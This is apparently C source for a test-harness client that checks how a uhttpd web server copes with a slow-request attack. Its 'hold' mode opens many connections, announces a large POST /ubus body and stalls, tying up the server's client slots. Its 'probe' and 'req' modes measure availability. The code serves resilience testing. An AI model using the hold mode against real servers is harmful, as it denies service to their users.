/*
 * uhttpd-ts raw HTTP abuse / probe client (runs on the Test Agent).
 *
 *   uhttpd_dos <host> <port> hold  <n> <seconds>
 *       open <n> connections, send a complete POST /ubus header announcing a
 *       large body, send a few body bytes and then stall, holding every
 *       connection open for <seconds> without ever finishing the body.
 *
 *   uhttpd_dos <host> <port> probe <count>
 *       issue <count> ordinary "GET /" requests on fresh connections and print
 *       "SERVED <k>/<count>", where k counts the replies that returned 200.
 *
 *   uhttpd_dos <host> <port> req <method> <path>
 *       issue one "<method> <path> HTTP/1.0" request and print
 *       "STATUS <code>" and "BYTES <n>" for the reply.
 *
 * Exit code is 0 unless the arguments are wrong.  The engine-side test reads
 * the "SERVED k/n" line to measure availability while the hold client pins the
 * server's client slots.
 *
 * Copyright (C) 2025-2026 Interpretica Unipessoal Lda
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <sys/time.h>

static int
connect_to(const char *host, int port, int timeout_ms)
{
	int fd = socket(AF_INET, SOCK_STREAM, 0);
	struct sockaddr_in sa;
	struct timeval tv = { .tv_sec = timeout_ms / 1000,
			      .tv_usec = (timeout_ms % 1000) * 1000 };

	if (fd < 0)
		return -1;

	memset(&sa, 0, sizeof(sa));
	sa.sin_family = AF_INET;
	sa.sin_port = htons(port);
	sa.sin_addr.s_addr = inet_addr(host);

	setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
	setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));

	if (connect(fd, (struct sockaddr *)&sa, sizeof(sa)) != 0) {
		close(fd);
		return -1;
	}
	return fd;
}

static int
do_hold(const char *host, int port, int n, int seconds)
{
	static const char req[] =
		"POST /ubus HTTP/1.1\r\n"
		"Host: uhttpd-ts\r\n"
		"Content-Length: 1000000\r\n"
		"\r\n"
		"{\"jsonrpc\":\"2.0\"";    /* headers complete, body never finishes */
	int   *fds = calloc(n, sizeof(*fds));
	int    held = 0;
	int    i;

	for (i = 0; i < n; i++) {
		fds[i] = connect_to(host, port, 2000);
		if (fds[i] < 0)
			continue;
		if (send(fds[i], req, sizeof(req) - 1, 0) > 0)
			held++;
	}
	printf("HELD %d/%d\n", held, n);
	fflush(stdout);

	sleep(seconds);

	for (i = 0; i < n; i++)
		if (fds[i] >= 0)
			close(fds[i]);
	free(fds);
	return 0;
}

static int
probe_once(const char *host, int port)
{
	static const char req[] = "GET / HTTP/1.0\r\n\r\n";
	char buf[512];
	int  fd = connect_to(host, port, 2000);
	int  served = 0;
	ssize_t r;

	if (fd < 0)
		return 0;

	if (send(fd, req, sizeof(req) - 1, 0) > 0) {
		r = recv(fd, buf, sizeof(buf) - 1, 0);
		if (r > 0) {
			buf[r] = 0;
			if (strstr(buf, " 200 ") != NULL)
				served = 1;
		}
	}
	close(fd);
	return served;
}

static int
do_probe(const char *host, int port, int count)
{
	int served = 0;
	int i;

	for (i = 0; i < count; i++) {
		served += probe_once(host, port);
		usleep(50000);
	}
	printf("SERVED %d/%d\n", served, count);
	fflush(stdout);
	return 0;
}

static int
do_req(const char *host, int port, const char *method, const char *path)
{
	char req[512];
	char buf[4096];
	int  fd = connect_to(host, port, 2000);
	int  status = 0;
	int  total = 0;
	ssize_t r;
	int  n;

	if (fd < 0) {
		printf("STATUS 0\nBYTES 0\n");
		return 0;
	}

	n = snprintf(req, sizeof(req), "%s %s HTTP/1.0\r\n\r\n", method, path);
	if (send(fd, req, n, 0) > 0) {
		char *sp;

		while ((r = recv(fd, buf, sizeof(buf) - 1, 0)) > 0) {
			if (total == 0) {
				buf[r] = 0;
				sp = strchr(buf, ' ');
				if (sp != NULL)
					status = atoi(sp + 1);
			}
			total += (int)r;
		}
	}
	close(fd);
	printf("STATUS %d\nBYTES %d\n", status, total);
	return 0;
}

int
main(int argc, char **argv)
{
	const char *host;
	int         port;

	if (argc < 4) {
		fprintf(stderr,
			"usage: %s <host> <port> hold <n> <seconds>\n"
			"       %s <host> <port> probe <count>\n"
			"       %s <host> <port> req <method> <path>\n",
			argv[0], argv[0], argv[0]);
		return 2;
	}

	host = argv[1];
	port = atoi(argv[2]);

	if (strcmp(argv[3], "hold") == 0 && argc == 6)
		return do_hold(host, port, atoi(argv[4]), atoi(argv[5]));
	if (strcmp(argv[3], "probe") == 0 && argc == 5)
		return do_probe(host, port, atoi(argv[4]));
	if (strcmp(argv[3], "req") == 0 && argc == 6)
		return do_req(host, port, argv[4], argv[5]);

	fprintf(stderr, "bad arguments\n");
	return 2;
}
